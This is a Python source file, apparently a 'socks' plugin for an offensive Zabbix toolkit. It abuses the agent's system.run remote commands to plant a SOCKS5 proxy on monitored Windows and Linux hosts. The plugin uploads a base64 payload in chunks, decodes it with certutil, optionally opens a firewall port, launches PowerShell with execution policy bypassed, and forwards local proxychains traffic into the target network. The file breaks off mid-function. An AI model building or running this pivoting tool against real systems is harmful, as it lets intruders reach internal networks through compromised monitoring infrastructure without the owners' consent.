from __future__ import annotations

import base64
import re
import socket
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from types import SimpleNamespace

from core.executor import AgentCheckError, UnsupportedItemError
from plugins._common import (
    execute_temp_item,
    format_execution_error,
    parse_bool,
    parse_int,
    parse_timeout,
    worker_executor,
)
from plugins._socks_servers import LINUX_SERVER_PY, WINDOWS_SERVER_PS1

MARKER = "zpt_socks"
PROBE_TOKEN = "ZPT_SOCKS_OK"
AGENT_PROBE_PORT = 10050
PID_POLL_SECONDS = 12
DISABLED_HINTS = (
    "remote command", "not enabled", "access denied", "permission denied",
    "privilege", "denied by agent", "denied by server",
)
WINDOWS_DIR_BASE = "C:\\Windows\\Temp"
CHCP_PREFIX = "cmd /c chcp 65001 > nul & "


def _win_cmd(command):
    """Run through cmd with UTF-8 active so localized tool output (certutil,
    netsh, PowerShell errors) reaches the API as readable text instead of
    codepage mojibake; same approach as the systemrun plugin."""
    return CHCP_PREFIX + command


def _win_dirpath_probe_cmd(dirpath):
    """Writable-directory probe for a space-free dirpath.

    Quote-free on purpose. Field report (DESKTOP-5CIBE3C, Russian Windows):
    `certutil -f -decode "in" "out"` sent through system.run lost its second
    quoted argument before certutil (certutil reported "expected at least 2
    parameters, received 1"), while single-quoted-path commands worked. Real
    agents mishandle inner \" escapes somewhere in the agent/cmd chain, so
    every Windows planting command below uses space-free paths and contains
    no double quotes at all.
    """
    return _win_cmd(
        f"mkdir {dirpath} 2>nul & type nul>{dirpath}\\probe.tmp"
        f" & if exist {dirpath}\\probe.tmp echo {PROBE_TOKEN}"
        f" & del {dirpath}\\probe.tmp 2>nul"
    )


def _win_file_exists_cmd(path):
    """Locale-independent existence check (never parse localized tool text)."""
    return _win_cmd(f"if exist {path} echo {PROBE_TOKEN}")


def _win_size_cmd(path):
    """File size in bytes on stdout (quote-free, %~zA works only on the
    command line, not in batch files)."""
    return _win_cmd(f"for %A in ({path}) do @echo %~zA")


def _win_chunk_cmd(path, chunk):
    """One base64 chunk into its own file, overwritten, plus a size report.

    Idempotent by design: agents may execute the same temp-item command
    several times (field report DESKTOP-5CIBE3C — every '>>' append
    duplicated the chunk and certutil then failed with ERROR_INVALID_DATA).
    The size probe is glued to the chunk without a space: cmd's echo stores
    the space before '&' in the file, which made every line one byte longer.
    """
    return _win_cmd(f">{path} echo {chunk}& for %A in ({path}) do @echo %~zA")


def _win_concat_cmd(paths, target):
    """Concatenate per-chunk files into the payload, overwritten, plus a
    size report (same idempotency argument as _win_chunk_cmd)."""
    return _win_cmd(
        f"copy /y /b {'+'.join(paths)} {target}"
        f" & for %A in ({target}) do @echo %~zA"
    )


def _reported_size(value):
    """Last standalone integer in a command output, or -1 when absent.

    A failed redirect or a missing file leaves %~zA empty, and an error text
    never ends with a bare number, so strict parsing keeps corruption loud.
    """
    lines = [
        line.strip() for line in str(value or "").splitlines() if line.strip()
    ]
    if lines and lines[-1].isdigit():
        return int(lines[-1])
    return -1


def _expected_sizes(chunks, newline=2):
    """Expected size of each per-chunk file (chunk + CRLF/LF terminator)."""
    return [len(chunk) + newline for chunk in chunks]


# ----------------------------------------------------------------- forward

FORWARD_LPORT = 1080
FORWARD_LBIND = "127.0.0.1"


def _read_exact(sock, size):
    data = b""
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            raise ConnectionError("connection closed by peer")
        data += chunk
    return data


class SocksForwarder(threading.Thread):
    """Local SOCKS relay: accepts SOCKS5 clients on 127.0.0.1:<lport> and
    tunnels each CONNECT through the planted remote server, so proxychains
    points at localhost once and survives target address changes."""

    def __init__(self, lbind, lport, remote_ip, remote_port):
        super().__init__(daemon=True, name=f"zpt-socks-fwd-{lport}")
        self.lbind = lbind
        self.lport = lport
        self.remote_ip = remote_ip
        self.remote_port = remote_port
        self.stop_event = threading.Event()
        self._clients = []
        self._clients_lock = threading.Lock()
        self.listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.listener.bind((lbind, lport))
        self.listener.listen(64)
        # A short accept timeout is required on Linux: closing a listening
        # socket from another thread does not wake a blocking accept() (the
        # kernel keeps the socket alive until the syscall returns), so stop()
        # would leave a still-connectable listener behind.
        self.listener.settimeout(0.5)

    def run(self):
        while not self.stop_event.is_set():
            try:
                client, _ = self.listener.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            if self.stop_event.is_set():
                try:
                    client.close()
                except OSError:
                    pass
                break
            with self._clients_lock:
                self._clients.append(client)
            threading.Thread(
                target=self._pump_client, args=(client,), daemon=True,
            ).start()
        self._close_all()

    def stop(self):
        self.stop_event.set()
        try:
            self.listener.close()
        except OSError:
            pass
        self._close_all()

    def _close_all(self):
        with self._clients_lock:
            clients = list(self._clients)
            self._clients.clear()
        for sock in clients:
            try:
                sock.close()
            except OSError:
                pass

    def _pump_client(self, client):
        remote = None
        try:
            client.settimeout(15)
            if _read_exact(client, 1)[0] != 5:
                return
            count = _read_exact(client, 1)[0]
            if count:
                _read_exact(client, count)
            client.sendall(b"\x05\x00")
            head = _read_exact(client, 4)
            if head[0] != 5 or head[1] != 1:
                _socks_reply(client, 7)
                return
            # Pass the client's destination (ATYP + addr + port) through to
            # the remote server verbatim, including domain names.
            if head[3] == 3:
                addr = bytes([head[3]]) + _read_exact(client, 1)
                addr += _read_exact(client, addr[1])
            elif head[3] in (1, 4):
                addr = bytes([head[3]]) + _read_exact(client, 4 if head[3] == 1 else 16)
            else:
                _socks_reply(client, 8)
                return
            dst_port = _read_exact(client, 2)
            remote = socket.create_connection(
                (self.remote_ip, self.remote_port), timeout=10,
            )
            remote.settimeout(15)
            remote.sendall(b"\x05\x01\x00")
            if _read_exact(remote, 2) != b"\x05\x00":
                _socks_reply(client, 1)
                return
            remote.sendall(b"\x05\x01\x00" + addr + dst_port)
            remote_reply = _read_exact(remote, 4)
            if remote_reply[1] != 0:
                _socks_reply(client, remote_reply[1])
                return
            bound = remote_reply[3]
            if bound == 3:
                _read_exact(remote, _read_exact(remote, 1)[0])
            elif bound == 4:
                _read_exact(remote, 16)
            else:
                _read_exact(remote, 4)
            _read_exact(remote, 2)
            client.settimeout(None)
            remote.settimeout(None)
            _socks_reply(client, 0)
            upstream = threading.Thread(
                target=_pump_bytes, args=(client, remote), daemon=True,
            )
            upstream.start()
            _pump_bytes(remote, client)
        except (OSError, ConnectionError, IndexError):
            pass
        finally:
            for sock in (client, remote):
                if sock is not None:
                    try:
                        sock.close()
                    except OSError:
                        pass


def _socks_reply(sock, code):
    try:
        sock.sendall(bytes([5, code, 0, 1, 0, 0, 0, 0, 0, 0]))
    except OSError:
        pass


def _pump_bytes(src, dst):
    try:
        while True:
            data = src.recv(16384)
            if not data:
                break
            dst.sendall(data)
    except OSError:
        pass
    finally:
        try:
            dst.shutdown(socket.SHUT_WR)
        except OSError:
            pass


def _pid_in_tasklist(csv_text, pid):
    """tasklist /fo csv quotes every field: "powershell.exe","1234","Console",..."""
    return f',"{pid}",' in str(csv_text or "")


def _quote_key(value):
    """Escape a value as a quoted Zabbix item key parameter (systemrun style)."""
    value = str(value)
    if "\x00" in value:
        raise ValueError("NUL byte is not allowed")
    if "\r" in value or "\n" in value:
        raise ValueError("multiline commands are not allowed")
    return '"' + value.replace('"', '\\"') + '"'


def _system_run_key(command, *, nowait=False):
    return f"system.run[{_quote_key(command)},{'nowait' if nowait else 'wait'}]"


def _recv_exact(sock, size):
    data = b""
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            break
        data += chunk
    return data


def _probe_through_proxy(endpoint_ip, endpoint_port, *, timeout=6.0):
    """Best-effort end-to-end check from the ZPT machine through the proxy.

    Connects to the proxy endpoint and asks it to CONNECT to the host's own
    agent port (127.0.0.1:10050 as seen from the target). A successful SOCKS
    CONNECT proves the whole chain: operator -> endpoint -> target network.
    """
    target = ("127.0.0.1", AGENT_PROBE_PORT)
    try:
        sock = socket.create_connection((endpoint_ip, endpoint_port), timeout=timeout)
    except OSError as error:
        return "unreachable", (
            f"could not open TCP to {endpoint_ip}:{endpoint_port} from this machine "
            f"({error}); the port may be reachable only from the Zabbix server side"
        )
    try:
        sock.settimeout(timeout)
        sock.sendall(b"\x05\x01\x00")
        greeting = _recv_exact(sock, 2)
        if len(greeting) < 2 or greeting[0] != 5 or greeting[1] != 0:
            return "no-socks", "the endpoint answered but not with a SOCKS5 no-auth greeting"
        request = (
            b"\x05\x01\x00\x01"
            + socket.inet_aton(target[0])
            + target[1].to_bytes(2, "big")
        )
        sock.sendall(request)
        reply = _recv_exact(sock, 10)
        if len(reply) < 2:
            return "no-reply", "no CONNECT reply from the proxy"
        if reply[1] == 0:
            return "ok", (
                f"CONNECT through the proxy succeeded "
                f"(target accepted TCP on {target[0]}:{target[1]})"
            )
        return "target-refused", (
            f"proxy works; CONNECT to {target[0]}:{target[1]} returned SOCKS code "
            f"{reply[1]} (the agent may bind another address or port)"
        )
    except OSError as error:
        return "probe-error", f"SOCKS handshake failed ({error})"
    finally:
        try:
            sock.close()
        except OSError:
            pass


class Plugin:
    name = "socks"
    aliases = ("proxy",)
    description = (
        "Launch a SOCKS5 proxy on hosts where the Zabbix agent allows remote "
        "commands (system.run); start/status/stop"
    )
    usage = r"""Usage:
  socks start [host=<host|all|list>] [port=7210] [bind=0.0.0.0|127.0.0.1|localhost]
              [firewall=yes|no] [timeout=120] [host_workers=5] [debug=yes|no]
  socks status [host=...] [port=7210]
  socks stop   [host=...] [port=7210]

What it does:
  'start' plants a small SOCKS5 server on the target host using only
  system.run (the script is uploaded as base64 chunks and decoded with
  certutil / base64), launches it with the nowait flag and verifies it.
  The server accepts SOCKS5 (no-auth, CONNECT only) on the chosen port and
  resolves DNS from the target host's vantage point.

Requirements:
  - Remote commands enabled on the agent (EnableRemoteCommands=1). The module
    probes system.run first and refuses to work if it is unavailable.
  - Windows targets: PowerShell 5.x (the relay is compiled via Add-Type).
    Linux targets: python3 on the host.

Notes:
  - The endpoint is anonymous: anyone who can reach <ip>:<port> can use it.
    Prefer bind=127.0.0.1 for local-only use and always run 'socks stop' when
    finished.
  - firewall=yes adds a Windows Firewall rule for the port (and 'socks stop'
    removes it). The agent typically runs as SYSTEM and may do this.
  - No SMB shares, no extra credentials: only system.run is used.

Examples:
  socks start port=7210
  socks start host=web01 port=8000 firewall=yes
  socks start host=all host_workers=10
  socks status host=web01
  socks stop
  socks forward host=web01 port=7210 lport=1080
  socks forward action=stop lport=1080
"""

    DEFAULT_PORT = 7210
    DEFAULT_TIMEOUT = 120
    DEFAULT_HOST_WORKERS = 5
    COMMANDS = ("start", "status", "stop", "forward")
    OPTION_NAMES = {
        "host", "port", "bind", "firewall", "timeout", "host_workers", "debug",
        "lport", "lbind", "ip", "action",
    }
    FORWARDERS = {}

    def _forward_local_bind(self, raw):
        lbind = str(raw.get("lbind", FORWARD_LBIND)).lower()
        if lbind == "localhost":
            lbind = "127.0.0.1"
        if lbind not in ("127.0.0.1", "0.0.0.0"):
            print("lbind must be 127.0.0.1, localhost, or 0.0.0.0.")
            return None
        return lbind
    LINUX_PY_NAME = "socks.py"
    WINDOWS_PS1_NAME = "zpt_socks_server.ps1"

    def execute(self, args, session):
        request = self._parse_request(args)
        if request is None:
            print(self.usage)
            return

        try:
            if request.command == "forward":
                self._cmd_forward(session, request)
                return

            targets, skipped = self._resolve_targets(session, request.host_selector)
            if skipped:
                self._print_skipped(skipped)
            if not targets:
                print("No matching hosts with a usable Zabbix agent interface.")
                return

            handler = {
                "start": self._host_start,
                "status": self._host_status,
                "stop": self._host_stop,
            }[request.command]
            if request.command == "start":
                print()
                print(
                    f"Launching SOCKS5 proxy on {len(targets)} host(s): "
                    f"port={request.port} bind={request.bind} "
                    f"firewall={'yes' if request.firewall else 'no'}"
                )
                print()
            failures = self._run_hosts(session, targets, request, handler)
            if failures:
                print(f"Done with errors: {failures} of {len(targets)} host(s) failed.")
            else:
                print(f"Done: {len(targets)} host(s) OK.")
        except Exception as error:
            print(f"socks error: {format_execution_error(error)}")

    # ------------------------------------------------------------------ parse

    def _parse_request(self, args):
        if not args:
            return None
        command = str(args[0]).strip().lower()
        if command not in self.COMMANDS:
            print("First argument must be one of: start, status, stop, forward.")
            return None

        raw = {}
        index = 1
        while index < len(args):
            token = str(args[index])
            if "=" not in token:
                print(f"Unknown argument: {token}")
                return None
            key, value = token.split("=", 1)
            key = key.strip().lower()
            if key not in self.OPTION_NAMES:
                print(f"Unknown option: {key}")
                return None
            raw[key] = value.strip()
            index += 1

        port = self.DEFAULT_PORT
        if "port" in raw:
            port = parse_int(raw["port"], "port", 1024, 65535)
            if port is None:
                return None

        bind = raw.get("bind", "0.0.0.0").lower()
        if bind not in ("0.0.0.0", "127.0.0.1", "localhost"):
            print("bind must be 0.0.0.0, 127.0.0.1, or localhost.")
            return None

        firewall = False
        if "firewall" in raw:
            firewall = parse_bool(raw["firewall"], "firewall")
            if firewall is None:
                return None

        timeout = parse_timeout(raw.get("timeout"), self.DEFAULT_TIMEOUT, 30, 600)
        if timeout is None:
            return None

        host_workers = parse_int(
            raw.get("host_workers", self.DEFAULT_HOST_WORKERS),
            "host_workers", 1, 100,
        )
        if host_workers is None:
            return None

        debug = None
        if "debug" in raw:
            debug = parse_bool(raw["debug"], "debug")
            if debug is None:
                return None

        lport = FORWARD_LPORT
        if "lport" in raw:
            lport = parse_int(raw["lport"], "lport", 1024, 65535)
            if lport is None:
                return None

        action = str(raw.get("action", "start")).strip().lower()
        if action not in ("start", "stop"):
            print("action must be start or stop.")
            return None

        lbind = self._forward_local_bind(raw)
        if lbind is None:
            return None

        return SimpleNamespace(
            command=command,
            host_selector=raw.get("host", "").strip() or None,
            port=port,
            bind=bind,
            firewall=firewall,
            timeout=timeout,
            host_workers=host_workers,
            debug=debug,
            lport=lport,
            lbind=lbind,
            action=action,
            ip=raw.get("ip", "").strip(),
        )

    # ---------------------------------------------------------------- targets

    def _resolve_targets(self, session, selector):
        if selector is None:
            selected = getattr(session, "selected_host", None)
            if selected is None:
                print("No host selected. Use 'use <host>' or specify host=<name|all>.")
                return [], []
            target, reason = self._validate_host(session, selected)
            return (
                ([target] if target else []),
                ([{"host": selected.technical_name, "reason": reason}] if reason else []),
            )

        value = str(selector).strip()
        all_hosts = session.hosts.list()
        if value.casefold() == "all":
            targets, skipped = [], []
            for host in all_hosts:
                if host.status != "0":
                    skipped.append({"host": host.technical_name, "reason": "host is disabled"})
                    continue
                target, reason = self._validate_host(session, host)
                if target:
                    targets.append(target)
                else:
                    skipped.append({"host": host.technical_name, "reason": reason})
            return targets, skipped

        requested = [item.strip() for item in value.replace(";", ",").split(",") if item.strip()]
        if not requested:
            print("host= is empty")
            return [], []

        targets, skipped, seen = [], [], set()
        for needle in requested:
            folded = needle.casefold()
            matches = [
                host for host in all_hosts
                if host.hostid == needle
                or host.technical_name.casefold() == folded
                or host.visible_name.casefold() == folded
            ]
            unique = {host.hostid: host for host in matches}
            if not unique:
                skipped.append({"host": needle, "reason": "host not found"})
                continue
            if len(unique) > 1:
                names = ", ".join(sorted(host.technical_name for host in unique.values()))
                skipped.append({"host": needle, "reason": f"ambiguous name: {names}"})
                continue
            host = next(iter(unique.values()))
            if host.hostid in seen:
                continue
            seen.add(host.hostid)
            if host.status != "0":
                skipped.append({"host": host.technical_name, "reason": "host is disabled"})
                continue
            target, reason = self._validate_host(session, host)
            if target:
                targets.append(target)
            else:
                skipped.append({"host": host.technical_name, "reason": reason})
        return targets, skipped

    @staticmethod
    def _validate_host(session, host):
        target = session.hosts.to_api_dict(host)
        interfaces = [
            item for item in target.get("interfaces", [])
            if str(item.get("type")) == "1"
        ]
        if not interfaces:
            return None, "Zabbix agent interface not found"
        if all(str(item.get("available", "0")) == "2" for item in interfaces):
            reason = next(
                (str(item.get("error")) for item in interfaces if item.get("error")),
                "agent interface is unavailable",
            )
            return None, reason
        return target, None

    @staticmethod
    def _agent_interface_id(target):
        interfaces = [
            item for item in target.get("interfaces", [])
            if str(item.get("type")) == "1"
        ]
        if not interfaces:
            return None
        interfaces.sort(
            key=lambda item: (
                str(item.get("main", "0")),
                str(item.get("available", "0")) != "2",
            ),
            reverse=True,
        )
        return interfaces[0].get("interfaceid")

    @staticmethod
    def _interface_ip(target, interfaceid):
        interfaces = [
            item for item in target.get("interfaces", [])
            if str(item.get("type")) == "1"
        ]
        for item in interfaces:
            if str(item.get("interfaceid")) == str(interfaceid):
                return str(item.get("ip") or "")
        return str(interfaces[0].get("ip") or "") if interfaces else ""

    # ---------------------------------------------------------------- helpers

    def _run_hosts(self, session, targets, request, handler):
        workers = min(request.host_workers, len(targets))
        failures = 0
        with ThreadPoolExecutor(max_workers=workers, thread_name_prefix="socks") as pool:
            futures = {
                pool.submit(self._safe_handler, handler, session, target, request): target
                for target in targets
            }
            for future in as_completed(futures):
                lines, failed = future.result()
                failures += failed
                print()
                for line in lines:
                    print(line)
        return failures

    def _safe_handler(self, handler, session, target, request):
        try:
            return handler(session, target, request), 0
        except Exception as error:
            host = str(target.get("host") or target.get("name") or target.get("hostid"))
            return [f"[SOCKS] {host}: ERROR: {format_execution_error(error)}"], 1

    @staticmethod
    def _print_skipped(skipped):
        print()
        print("SKIPPED HOSTS")
        print("-" * 78)
        for item in skipped:
            print(f"{item['host']}: {item['reason']}")
        print()

    def _run_command(
        self, session, executor, target, command, *,
        interfaceid, timeout=60, nowait=False, debug=None,
    ):
        key = _system_run_key(command, nowait=nowait)
        executor.validate_key(key, feature="socks module")
        value = execute_temp_item(
            session,
            executor=executor,
            host=target.get("host"),
            hostid=target["hostid"],
            interfaceid=interfaceid,
            key=key,
            interval=1,
            timeout=timeout,
            item_timeout=min(timeout, 120),
            debug=debug,
        )
        return str(value or "")

    def _detect_os(self, session, executor, target, interfaceid, debug=None):
        hostid = str(target.get("hostid") or "")
        context_key = f"socks_os:{hostid}"
        getter = getattr(session, "get_context", None)
        if callable(getter):
            cached = getter(context_key)
            if cached in ("windows", "linux"):
                return cached
        try:
            value = execute_temp_item(
                session,
                executor=executor,
                host=target.get("host"),
                hostid=target["hostid"],
                interfaceid=interfaceid,
                key="system.uname",
                interval=1,
                timeout=45,
                item_timeout=30,
                debug=debug,
            )
        except Exception:
            value = ""
        text = str(value or "").casefold()
        if any(token in text for token in ("windows", "microsoft", "mingw")):
            os_type = "windows"
        elif text:
            os_type = "linux"
        else:
            os_type = "windows"
            print(
                f"[SOCKS] {target.get('host')}: system.uname unavailable; "
                "assuming windows"
            )
        setter = getattr(session, "set_context", None)
        if callable(setter):
            try:
                setter(context_key, os_type)
            except Exception:
                pass
        return os_type

    @staticmethod
    def _system_run_disabled_text(error):
        text = str(error).strip()
        hint = ""
        lowered = text.lower()
        if any(marker in lowered for marker in DISABLED_HINTS):
            hint = " The agent reported that remote commands are not enabled."
        return (
            "system.run is unavailable on this agent." + hint +
            " Remote commands must be allowed: EnableRemoteCommands=1 in the "
            "agent configuration (Zabbix 6.0+ also needs AllowKey=system.run[*] "
            "or default), and the API user needs permission to run them. "
            f"Original error: {text}"
        )

    def _probe_system_run(self, session, executor, target, os_type, *, interfaceid, debug):
        """Verify system.run works; return the effective OS type."""
        windows_probe = f"cmd /c echo {PROBE_TOKEN}"
        linux_probe = f"echo {PROBE_TOKEN}"
        probes = (
            [(os_type, windows_probe if os_type == "windows" else linux_probe)]
            if os_type == "windows"
            else [(os_type, linux_probe)]
        )
        # On OS-detection uncertainty try both command shells before failing.
        if os_type == "windows":
            probes.append(("linux", linux_probe))
        else:
            probes.append(("windows", windows_probe))
        last_error = None
        for effective_os, command in probes:
            try:
                output = self._run_command(
                    session, executor, target, command,
                    interfaceid=interfaceid, timeout=30, debug=debug,
                )
            except (AgentCheckError, UnsupportedItemError, TimeoutError) as error:
                last_error = error
                continue
            if PROBE_TOKEN in output:
                return effective_os
            last_error = RuntimeError(f"unexpected probe output: {output!r}")
        raise RuntimeError(self._system_run_disabled_text(last_error))

    def _wait_for_pid(self, read_pidfile, seconds=PID_POLL_SECONDS):
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            try:
                value = str(read_pidfile() or "").strip()
            except Exception:
                value = ""
            if value.isdigit():
                return int(value)
            time.sleep(1)
        return None

    @staticmethod
    def _plan_chunks(payload, max_key_length):
        max_key = int(max_key_length or 4096)
        # Overhead of system.run["cmd /c chcp 65001 > nul & >>"<path>" echo
        # <chunk>",wait] plus a safety margin.  The Windows commands carry no
        # inner double quotes (see _win_dirpath_probe_cmd), so backslash
        # escaping inside the key parameter does not apply to them.
        overhead = 220
        size = max_key - overhead
        if size < 200:
            raise RuntimeError(
                f"The item key limit on this server ({max_key} characters) is too "
                "small to plant the SOCKS5 script through system.run commands; "
                "Zabbix 5.0+ (2048-character keys) is required for the socks module."
            )
        size = min(size, 3000)
        return [payload[index:index + size] for index in range(0, len(payload), size)]

    @staticmethod
    def _endpoint_ip(target, interfaceid):
        ip = Plugin._interface_ip(target, interfaceid)
        return ip or "<target-agent-ip>"

    @staticmethod
    def _windows_base_candidates(run):
        """Ordered base directories for planting; every path is space-free.

        C:\\Windows\\Temp first (never contains spaces, writable for the
        default LocalSystem agent account). %TEMP% as fallback, but only in
        its short (8.3) form when the raw path contains whitespace, so every
        later command can stay quote-free.
        """
        candidates = [WINDOWS_DIR_BASE]
        temp = run(_win_cmd("echo %TEMP%"), timeout=20).strip()
        if re.match(r"^[A-Za-z]:\\", temp) and not re.search(r"\s", temp):
            if temp.rstrip("\\").casefold() != WINDOWS_DIR_BASE.casefold():
                candidates.append(temp.rstrip("\\"))
            return candidates
        short = run(
            "powershell -NoProfile -Command "
            "(New-Object -ComObject Scripting.FileSystemObject)"
            ".GetFolder($env:TEMP).ShortPath",
            timeout=60,
        ).strip()
        if re.match(r"^[A-Za-z]:\\", short) and not re.search(r"\s", short):
            candidates.append(short.rstrip("\\"))
        return candidates

    def _pick_windows_dirpath(self, run):
        """First candidate directory that survives the write probe."""
        tried = []
        for base in self._windows_base_candidates(run):
            dirpath = base.rstrip("\\") + "\\" + MARKER
            tried.append(dirpath)
            if PROBE_TOKEN in run(_win_dirpath_probe_cmd(dirpath), timeout=30):
                return dirpath
        raise RuntimeError(
            "no writable directory for planting was found on the host "
            f"(tried: {'; '.join(tried)})"
        )

    def _find_windows_dirpath(self, run, port):
        """Directory that already holds the planted artifacts (status/stop).

        The server may live in a fallback directory when C:\\Windows\\Temp was
        not writable at planting time, so candidates are checked for the pid
        file first; a fresh probe only runs when nothing is planted yet.
        """
        pid_name = f"zpt_socks_{port}.pid"
        for base in self._windows_base_candidates(run):
            dirpath = base.rstrip("\\") + "\\" + MARKER
            if PROBE_TOKEN in run(
                _win_file_exists_cmd(dirpath + "\\" + pid_name), timeout=20
            ):
                return dirpath
        return self._pick_windows_dirpath(run)

    @staticmethod
    def _windows_b64_diag_cmd(b64_path):
        """Compact quote-free probe of the planted b64 file: line count,
        first/last line lengths and the first characters."""
        return (
            "powershell -NoProfile -Command "
            f"$c=Get-Content {b64_path}; "
            "$c.Count; $c[0].Length; $c[-1].Length; "
            "$c[0].Substring(0, [Math]::Min(48, $c[0].Length))"
        )

    def _windows_b64_diagnostics(self, run, b64_path):
        try:
            probe = run(self._windows_b64_diag_cmd(b64_path), timeout=60)
        except Exception as error:
            probe = f"unreadable ({error})"
        return f"lines/firstlen/lastlen/head: {str(probe).strip()!r}"


    @staticmethod
    def _summary_lines(host, ip, port, pid, os_type, verify):
        kind = "powershell (C# relay)" if os_type == "windows" else "python3"
        return [
            "=" * 78,
            f"SOCKS5 PROXY RUNNING on {host}",
            "=" * 78,
            f"  Endpoint    : {ip}:{port}",
            f"  Process     : pid {pid} ({kind})",
            f"  Local check : {verify}",
            "  Usage       : curl --socks5-hostname "
            f"{ip}:{port} http://internal-host/PATH",
            f"                proxychains4: socks5 {ip} {port}",
            f"                Proxifier and similar tools: SOCKS5 {ip}, port {port}",
            f"  Stop        : socks stop host={host} port={port}",
            "  Note        : anonymous proxy open to everyone who can reach the",
            f"                endpoint {ip}:{port}; run 'socks stop' when finished.",
        ]

    # ------------------------------------------------------------------ start

    def _host_start(self, session, target, request):
        host = str(target.get("host") or target.get("name") or target.get("hostid"))
        interfaceid = self._agent_interface_id(target)
        debug = request.debug
        with worker_executor(session) as executor:
            os_type = self._detect_os(session, executor, target, interfaceid, debug)
            os_type = self._probe_system_run(
                session, executor, target, os_type,
                interfaceid=interfaceid, debug=debug,
            )
            print(f"[SOCKS] {host}: system.run works ({os_type})")
            if os_type == "windows":
                return self._start_windows(session, executor, target, request, interfaceid)
            return self._start_linux(session, executor, target, request, interfaceid)

    def _cmd_forward(self, session, request):
        lport = request.lport
        if request.action == "stop":
            forwarder = self.FORWARDERS.pop(lport, None)
            if forwarder is None:
                print(f"No forwarder running on local port {lport}.")
                return
            forwarder.stop()
            forwarder.join(timeout=5)
            print(f"Forwarder on {forwarder.lbind}:{lport} stopped.")
            return
        existing = self.FORWARDERS.get(lport)
        if existing is not None and existing.is_alive():
            print(
                f"Forwarder already listening on {existing.lbind}:{lport} -> "
                f"{existing.remote_ip}:{existing.remote_port}."
            )
            return
        ip = request.ip
        if not ip:
            targets, skipped = self._resolve_targets(session, request.host_selector)
            if skipped:
                self._print_skipped(skipped)
            if not targets:
                print("No matching hosts with a usable Zabbix agent interface.")
                return
            if len(targets) > 1:
                print(
                    "socks forward needs one host (host=<name>) or an explicit "
                    f"ip=...; {len(targets)} matched."
                )
                return
            target = targets[0]
            ip = self._endpoint_ip(target, self._agent_interface_id(target))
        try:
            forwarder = SocksForwarder(request.lbind, lport, ip, request.port)
        except OSError as error:
            print(f"Cannot bind {request.lbind}:{lport}: {error}")
            return
        forwarder.start()
        self.FORWARDERS[lport] = forwarder
        print(f"[SOCKS] forward: {request.lbind}:{lport} -> {ip}:{request.port}")
        print("  proxychains.conf: socks5 " + request.lbind + f" {lport}")
        print(f"  stop: socks forward action=stop lport={lport}")

    def _start_windows(self, session, executor, target, request, interfaceid):
        host = str(target.get("host") or target.get("name"))
        port = request.port
        run = lambda command, **kwargs: self._run_command(
            session, executor, target, command,
            interfaceid=interfaceid, debug=request.debug, **kwargs,
        )

        dirpath = self._pick_windows_dirpath(run)
        b64_path = dirpath + "\\z.b64"
        ps1_path = dirpath + "\\" + self.WINDOWS_PS1_NAME
        pid_file = dirpath + f"\\zpt_socks_{port}.pid"
        err_file = dirpath + f"\\zpt_socks_{port}.err"
        rule_name = f"ZPT_SOCKS_{port}"

        payload = base64.b64encode(WINDOWS_SERVER_PS1.encode("ascii")).decode("ascii")
        max_key = int(executor.max_item_key_length or 4096)
        for attempt in range(3):
            chunks = self._plan_chunks(payload, max_key >> attempt)
            chunk_paths = [
                f"{dirpath}\\z_c{i}.b64" for i in range(1, len(chunks) + 1)
            ]
            expected = _expected_sizes(chunks)
            detail = ""
            print(f"[SOCKS] {host}: planting server script ({len(chunks)} step(s))")
            # Stale files from a previous attempt or run must not leak into
            # the copy: chunk files are overwritten but z.b64 is rebuilt.
            run(_win_cmd(f"del {dirpath}\\z_c*.b64 {b64_path} 2>nul"), timeout=20)
            for index, (chunk, path, want) in enumerate(
                zip(chunks, chunk_paths, expected), start=1
            ):
                # Every chunk goes to its own file with '>' and reports its
                # size (field report DESKTOP-5CIBE3C: the agent re-executes
                # temp-item commands, so '>>' appends duplicated chunks and
                # certutil failed with ERROR_INVALID_DATA).
                out = run(_win_chunk_cmd(path, chunk), timeout=30)
                got = _reported_size(out)
                if got != want:
                    detail = (
                        f"chunk {index}/{len(chunks)} file is {got} bytes, "
                        f"expected {want} - the command was truncated or "
                        "failed silently"
                    )
                    break
                print(f"[SOCKS] {host}: planting {index}/{len(chunks)}")
            if not detail:
                out = run(_win_concat_cmd(chunk_paths, b64_path), timeout=60)
                got = _reported_size(out)
                want = sum(expected)
                if got != want:
                    detail = (
                        f"concatenated b64 is {got} bytes, expected {want} - "
                        "chunk files were lost or modified after planting"
                    )
            if not detail:
                break
            if attempt < 2:
                print(
                    f"[SOCKS] {host}: {detail}; retrying with smaller chunks "
                    f"(key limit {max_key >> (attempt + 1)})"
                )
            else:
                raise RuntimeError(
                    "planting failed: " + detail
                    + f"; b64 file: {self._windows_b64_diagnostics(run, b64_path)}"
                )

        decoded = run(_win_cmd(f"certutil -f -decode {b64_path} {ps1_path}"), timeout=60)
        # Success is checked by the existence of the decoded file, never by
        # parsing certutil text: the localized success message on non-English
        # Windows does not contain the word "decoded".
        if PROBE_TOKEN not in run(_win_file_exists_cmd(ps1_path), timeout=20):
            raise RuntimeError(
                f"certutil decode failed: {decoded[:200]!r}; "
                f"b64 file: {self._windows_b64_diagnostics(run, b64_path)}"
            )
        run(_win_cmd(f"del {b64_path} {dirpath}\\z_c*.b64 2>nul"), timeout=20)

        if request.firewall:
            # Delete-then-add keeps the rule unique when the agent re-executes
            # this command (a plain add would pile up same-name rules).
            fw = run(_win_cmd(
                f"netsh advfirewall firewall delete rule name={rule_name} >nul"
                f" & netsh advfirewall firewall add rule name={rule_name} "
                f"dir=in action=allow protocol=TCP localport={port}",
            ), timeout=30)
            added = "ok" in fw.casefold()
            print(
                f"[SOCKS] {host}: firewall rule {rule_name}: "
                + ("added" if added else f"not added ({fw.splitlines()[0][:80] if fw else 'no output'})")
            )

        run(_win_cmd(
            f"powershell -NoProfile -ExecutionPolicy Bypass -File {ps1_path} "
            f"-Port {port} -Bind {request.bind}"
        ), nowait=True, timeout=30)
        print(f"[SOCKS] {host}: launch issued (nowait), waiting for pid file")

        pid = self._wait_for_pid(lambda: run(_win_cmd(f"type {pid_file} 2>nul"), timeout=20))
        if pid is None:
            error_log = ""
            try:
